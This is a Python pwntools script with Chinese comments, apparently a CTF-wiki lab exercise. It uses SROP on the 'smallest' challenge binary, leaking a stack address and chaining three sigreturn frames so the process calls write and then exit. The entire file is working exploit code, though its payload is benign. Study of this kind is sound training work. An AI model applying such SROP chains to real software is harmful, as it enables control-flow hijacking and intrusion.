#!/usr/bin/env python3
# 实验 2A - CTF-wiki 高级 ROP: SROP 的进阶用法 "system call chains" (例题 smallest)
#
# wiki 的 SROP 页面在 "system call chains" 一节指出: 只要做两处修改, 就能用 Signal Frame 连续调用系统调用:
#   (1) 控制 rsp, 让它指向下一个 frame;
#   (2) 把 frame 里的 rip 指向 "syscall; ret" 而不是单独的 syscall。
# 本脚本在 smallest 上把它做出来: 前两步 (泄露栈地址) 和 exp.py 相同, 之后一共触发 3 次 sigreturn,
# 中间不再需要任何输入, 连续完成两个系统调用:
#     write(1, "SROP chain ok!\n", 15)  -->  exit(0)
# 两个 frame 能自动衔接的关键是 write 的返回值: 它等于写出的字节数, 所以让 write 正好写 15 字节,
# 返回后 rax = 15; ret 再弹出一个 "syscall; ret" 地址, 于是立刻又是一次 rt_sigreturn, 恢复第二个 frame。
#
# 用法: python3 exp_chain.py       (不需要交互, 跑完进程以 exit(0) 正常结束)
import sys
import time
from pwn import *

context(os='linux', arch='amd64')

elf = ELF('./smallest', checksec=False)
start_addr = elf.entry
syscall_ret_addr = next(elf.search(asm('syscall; ret'), executable=True))

sh = process('./smallest')


def trigger_sigreturn():
    """发 15 字节: read 返回 15 => rax = 15; 返回地址填 syscall; ret, 执行 rt_sigreturn (与 exp.py 相同)"""
    time.sleep(0.1)
    sh.send(p64(syscall_ret_addr) + b'b' * 7)
    time.sleep(0.1)


# ---- 第 1、2 步: 与 exp.py 相同, 先泄露一个栈地址 ----
sh.send(p64(start_addr) * 3)
time.sleep(0.1)
sh.send(p64(start_addr + 3)[:1])
leak = sh.recvn(0x400)
stack_addr = u64(leak[8:16])
if not 0x7f0000000000 <= stack_addr < 0x800000000000:
    sys.exit('[!] 泄露失败: leak[8:16] = %#x 不像栈地址' % stack_addr)
log.success('泄露到栈地址: %#x', stack_addr)

# ---- 第 3 步: 第 1 次 sigreturn => read(0, stack_addr, 0x400), 把下面两个 frame 读到已知地址上 ----
frame = SigreturnFrame()
frame.rax, frame.rdi, frame.rsi, frame.rdx = constants.SYS_read, 0, stack_addr, 0x400
frame.rsp, frame.rip = stack_addr, syscall_ret_addr
sh.send(p64(start_addr) + b'a' * 8 + bytes(frame))
trigger_sigreturn()

# ---- 第 4 步: 读入两个 frame 和要输出的字符串 ----
# 新栈 (stack_addr 处) 的布局, 偏移都是相对 stack_addr 的:
#   +0x000  start 地址          read 返回后 ret 用它回到 start 再读一次 (读 15 字节用)
#   +0x008  (稍后被那 15 字节盖成 "syscall; ret" 地址)
#   +0x010  frame 1 (304 字节): write(1, 字符串, 15)
#   +0x140  "syscall; ret" 地址  frame 1 的 write 返回后 ret 弹出它, 紧接着就是第 3 次 sigreturn
#   +0x148  frame 2 (304 字节): exit(0)
#   +0x280  字符串 "SROP chain ok!\n" (正好 15 字节)
off_ret, off_frame1, off_ret2, off_frame2, off_msg = 0x000, 0x010, 0x140, 0x148, 0x280
message = b'SROP chain ok!\n'                      # 15 字节: write 的返回值 = 15 = rt_sigreturn 的调用号

frame1 = SigreturnFrame()
frame1.rax, frame1.rdi = constants.SYS_write, 1
frame1.rsi, frame1.rdx = stack_addr + off_msg, len(message)
frame1.rsp, frame1.rip = stack_addr + off_ret2, syscall_ret_addr

frame2 = SigreturnFrame()
frame2.rax, frame2.rdi = constants.SYS_exit, 0
frame2.rsp, frame2.rip = stack_addr, syscall_ret_addr

chain = flat({off_ret: p64(start_addr), off_frame1: bytes(frame1), off_ret2: p64(syscall_ret_addr),
              off_frame2: bytes(frame2), off_msg: message}, filler=b'\x00')
assert len(chain) <= 0x400
sh.send(chain)

# ---- 第 5 步: 读入 15 字节 => 第 2 次 sigreturn, 恢复 frame 1 ----
trigger_sigreturn()
# write 返回后 rax = 15, ret 弹出 +0x140 处的 "syscall; ret" => 第 3 次 sigreturn, 恢复 frame 2 => exit(0)

out = sh.recvrepeat(1)
code = sh.poll(block=True)                        # 等进程结束并取回退出码
print('write 输出的内容: %r' % out)
print('进程退出码: %s (exit(0) 正常结束, 没有崩溃)' % code)
sys.exit(0 if out == message and code == 0 else 1)
